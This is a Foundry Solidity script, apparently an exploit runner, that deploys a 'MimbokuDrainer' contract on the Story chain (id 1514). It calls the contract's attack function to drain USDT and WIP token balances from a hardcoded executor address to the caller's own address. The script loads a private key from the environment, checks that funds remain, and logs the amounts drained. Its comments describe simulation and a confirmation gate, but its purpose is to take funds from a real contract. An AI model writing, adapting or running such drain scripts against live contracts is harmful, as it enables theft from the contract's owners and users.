// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Script, console2} from "forge-std/Script.sol";
import {MimbokuDrainer, IERC20B} from "../src/MimbokuDrainer.sol";

/// @notice Guarded execution script. Run without --broadcast for simulation.
///         submit.sh requires CONFIRM_BROADCAST=YES before passing --broadcast.
contract DrainScript is Script {
    address constant EXECUTOR = 0x0fe03B89E33A1d8bebEBe1587Be7D6Da154AAb7f;
    address constant USDT = 0x674843C06FF83502ddb4D37c2E09C01cdA38cbc8;
    address constant WIP = 0x1514000000000000000000000000000000000000;

    function run() external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address sender = vm.addr(pk);

        console2.log("chain id:", block.chainid);
        console2.log("sender:", sender);
        console2.log("executor USDT:", IERC20B(USDT).balanceOf(EXECUTOR));
        console2.log("executor WIP:", IERC20B(WIP).balanceOf(EXECUTOR));

        require(block.chainid == 1514, "wrong chain: expected Story 1514");
        uint256 usdtBefore = IERC20B(USDT).balanceOf(EXECUTOR);
        uint256 wipBefore = IERC20B(WIP).balanceOf(EXECUTOR);
        require(usdtBefore > 0 || wipBefore > 0, "executor residue already drained");
        require(sender.balance > 0, "need IP for gas");

        vm.startBroadcast(pk);
        MimbokuDrainer drainer = new MimbokuDrainer();
        (uint256 u, uint256 w) = drainer.attack(sender);
        console2.log("drained USDT:", u);
        console2.log("drained WIP:", w);
        vm.stopBroadcast();
    }
}
